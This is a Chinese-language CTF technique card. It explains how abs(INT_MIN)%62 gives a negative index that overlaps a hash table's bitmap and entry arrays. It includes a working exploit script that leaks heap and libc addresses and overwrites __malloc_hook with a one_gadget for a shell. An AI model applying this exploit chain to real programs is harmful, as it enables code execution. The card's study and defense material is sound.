---
id: binary-pwn-heap-abs-intmin-negative-index-bitmap-entries-overlap
title: 自定义哈希表 abs(INT_MIN)%62 得负下标：bitmaps 与 entries 数组负索引重合，bitmap 预言机泄露堆地址并伪造 entry 打通 __malloc_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: abs-intmin-negative-index-bitmap-entries-overlap
tags:
- pwn
- heap
- integer-overflow
- signedness
- abs
- int-min
- negative-index
- hash-table
- bitmap
- heap-leak
- heap-overflow
- malloc-hook
- z3
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:46:38+08:00'
  notes: 已对照原文全文核对（本卡对应题目代码与脚本均以正文文本给出，3 张图不涉及）：abs(0x80000000)=0x80000000、idx=abs(hash1)%62 与原文「hash1 返回 0x8000000（原文笔误，实为 0x80000000）得 idx=-2，bitmaps 与 entries 重合」一致；find_by_name 的 check/entries 遍历、more.py 的 z3 约束、利用脚本（32 位 add_entry/print_entry 泄露 res+0x500000000000、伪造 entry、edit 0x2d1 + add 0x300 改 top size 泄 libc raddr()-0x3c4e18、__malloc_hook 写 libc+0xf1147）均与原文脚本一致；已把 PoC 中「z3 生成的第 i 位名字」注释改为如实说明（idx>=12 切 payload、idx<12 调 more.py）并同步 staging。未验证点：未复跑利用（依赖具体堆布局）；one_gadget 为对 libc+0xf1147 的通用解读；3 张图不涉及本题。dedup 与既有 abs(INT_MIN) 系列非同链（另卡为栈溢出/长度绕过/vtable），候选均 related/new。
url: /docs/binary/pwn/heap/binary-pwn-heap-abs-intmin-negative-index-bitmap-entries-overlap/
draft: false
kb_aliases:
- abs(INT_MIN) 负下标
- abs(0x80000000)=0x80000000
- 哈希表负索引重合
- bitmaps entries 重叠
- bitmap 预言机泄露堆地址
- 伪造 entry 打 malloc_hook
- 哈希位图 oracle
---

## 一句话结论

自定义存储程序的桶下标写成 `idx = abs(hash1(name)) % 62`：构造一个 `hash1` 返回 `0x80000000`（INT_MIN）的名字时，`abs(INT_MIN)` 溢出仍为负数、`%62` 得 `-2`；负下标让全局数组 `bitmaps[]` 与 `entries[]` 相互重合，于是操作 bitmap 就能探测/改写 entry——先用 `check()` 的位判定当 oracle 逐位泄露堆指针，再伪造 entry 读越界内存（改 top size 泄露 libc），最后覆盖 `__malloc_hook` 为 one_gadget 拿 shell。

## 原理

- **abs(INT_MIN) 仍是负数**：32 位补码下 `-2147483648` 取绝对值溢出，`abs(INT_MIN) == INT_MIN == 0x80000000`；C 的负数取模向 0 截断，`-2147483648 % 62 = -2`。
- **代码结构**（原文反编译）：
  ```c
  v2 = hash1(name); v3 = hash2(name); v4 = hash3(name);
  idx = abs(v2) % 62;
  add_entries(idx, name, value);
  return add_bitmaps(idx, v3, v4);
  ```
  idx 设计范围是 0..61；负值使 `entries[idx]`、`bitmaps[idx]` 越界下标到数组之前的内存。按原文的全局布局，`idx = -2` 时 `bitmaps[]` 与 `entries[]` 恰好重叠，操作 bitmap 等价于操作 entries。
- **bitmap 预言机**：`find_by_name(name)` 先 `check(idx, hash2, hash3)` 查 bitmap 位，命中才遍历链表返回值、否则返回 "No such entry!"。用求解器找满足位约束的名字（hash1 落目标桶、hash2/hash3 落目标位），"是否命中"就变成一个可以由响应观测的 1-bit oracle，逐位累计即可还原一个堆指针。
- **从泄露到控制**：得到堆地址后可以伪造 entry（name/value/next 指针）；再借 `edit_entry`/`add_entry` 改条目 size（如 0x2d1）与申请 0x300 块触发 `top chunk` 行为，从 `print_entry` 读出 main_arena 指针（泄露 libc）；最后把 `__malloc_hook` 写成 `libc.address + 0xf1147`（one_gadget），下一次 malloc 触发 shell。
- **z3 辅助**：`more.py` 求解 6 字节名字 (a..h) 使 `(((0x1337*a+1)*b+1)*c+1)*d+1)*g+1)*h+1` 满足 `%62` 落点与 hash2/hash3 的 5 位位值约束，正是为每个 bit 生成名字。

## 触发条件

- 目标用 `abs(hash) % N` 选桶，未做非负/范围校验，且负下标能落到另一全局数组（布局相关，需本地复现确认）。
- 能构造出 hash1 == 0x80000000 的 name（可用 z3 求解或有限爆破）。
- 存在按 name 增/查/改条目并返回可观测差异的接口。

## 利用步骤

1. 逆 hash1/hash2/hash3，用 z3（`more.py`）求满足目标桶与位约束的 6 字节名字。
2. 对 32 个位各 `add_entry(name_i, 0x10, '123')`；用触发 `idx=-2` 的名字 `thename` 建条目。
3. 逐个 `print_entry(name_i)`，命中则 `res |= 1 << (12+i)`，得到泄露的堆指针（脚本再 `+0x500000000000` 得基址）。
4. 用伪造 entry 与 `edit_entry(thename, p64(0x2d1))` 等手段，`add_entry('1234', 0x300, ...)` 后从 `print_entry(thename)` 读 16 字节泄露 libc（`raddr()-0x3c4e18`）。
5. 覆盖 `__malloc_hook` 为 one_gadget（`libc + 0xf1147`），触发 malloc。

## PoC

```python
# 利用骨架（原文脚本节选）
thename = '\xa1\xf8\xe6\xa9'          # hash1 -> INT_MIN，idx = -2
a = []
for i in range(32):
    a.append(getcheck(12 + i))        # 第 i 位名字：原文 getcheck(idx>=12) 切 payload 预生成名，idx<12 时调 more.py 现算
    add_entry(a[i], 0x10, '123')
add_entry(thename, 0x10, 'val')

res = 0
for i in range(32):
    print_entry(a[i])
    if "No such entry!" in rl():
        continue
    res += 1 << (12 + i)              # bitmap 预言机逐位泄露堆指针
heap_addr = res + 0x500000000000

pl = p64(0) * 1 + p64(heap_addr + 0xc30) + p64(heap_addr + 0xd38 + (0x1000 << 47))
add_entry(getcheck(5), 0x80, pl)      # 伪造 entry
edit_entry(thename, p64(0x2d1))       # 改 size，走 top chunk 泄露
add_entry('1234', 0x300, '1234')
print_entry(thename)                  # 读 16 字节
libc_addr = raddr() - 0x3c4e18

pl = p64(0x21) + '1234\x00\x00\x00\x00' + p64(0) * 4 + p64(heap_addr + 0xd40) + \
     p64(libc.symbols['__malloc_hook'] + (0x8 << 48))
edit_entry(thename, pl)
edit_entry('1234', p64(libc.address + 0xf1147))   # __malloc_hook = one_gadget
p.interactive()
```

```python
# more.py：z3 求满足位约束的 6 字节名字（节选）
i = ((((((0x1337*a + 1)*b + 1)*c + 1)*d + 1)*g + 1)*h + 1)
s.add(a < 256, b < 256, c < 256, d < 256, g < 256, h < 256, i <= 0x7eFFFFFF, i > 0)
s.add(i % 62 == 61) if tmp >= 32 else s.add((i + 2) % 62 == 0)
# 另按位加 hash2/hash3 的 5 位输出约束
```

## 变体与关联

- 关联：[[binary-pwn-stack-abs-intmin-negative-remainder-stack-overflow]]（`abs(INT_MIN)` 负余数 + `&0xff` 绕长度检查→栈溢出）；[[binary-pwn-heap-abs-intmin-length-bypass-bss-fake-chunk-tcache-got]]（负余数转 `size_t` 成超大长度→堆溢出 + tcache 打 GOT）；[[binary-pwn-heap-cpp-abs-intmin-vtable-2byte-swap-type-confusion-arbitrary-rw]]（负下标越界写 vtable 做类型混淆）。本卡是负下标落在"另一全局数组"上形成数组重合/位图预言机。
- 变体：`idx` 为 -1/-2 时可能命中相邻全局指针表或计数变量；无 z3 时可对名字做部分爆破或离线预计算。
- 边界：依赖编译布局与数组相邻关系，不同版本需在本地确认负下标落点；oracle 依赖服务端对"命中/未命中"的不同响应。

## 检测与防御

- 防御：`abs` 结果先转无符号再取模（`(size_t)abs(h) % N`）或对结果做 0..N-1 范围校验；避免用 `abs` 生成索引；边界输入（INT_MIN 等）做单测/ASAN。
- 审计：全局搜索 `abs(...) %`/`abs(...) /` 的下标用法；负下标可能命中相邻全局变量即为漏洞点。
- 响应：对 CTF 之外的真实程序，此类整数符号缺陷会造成越界读/写与信息泄露，应作为高危缺陷修复。
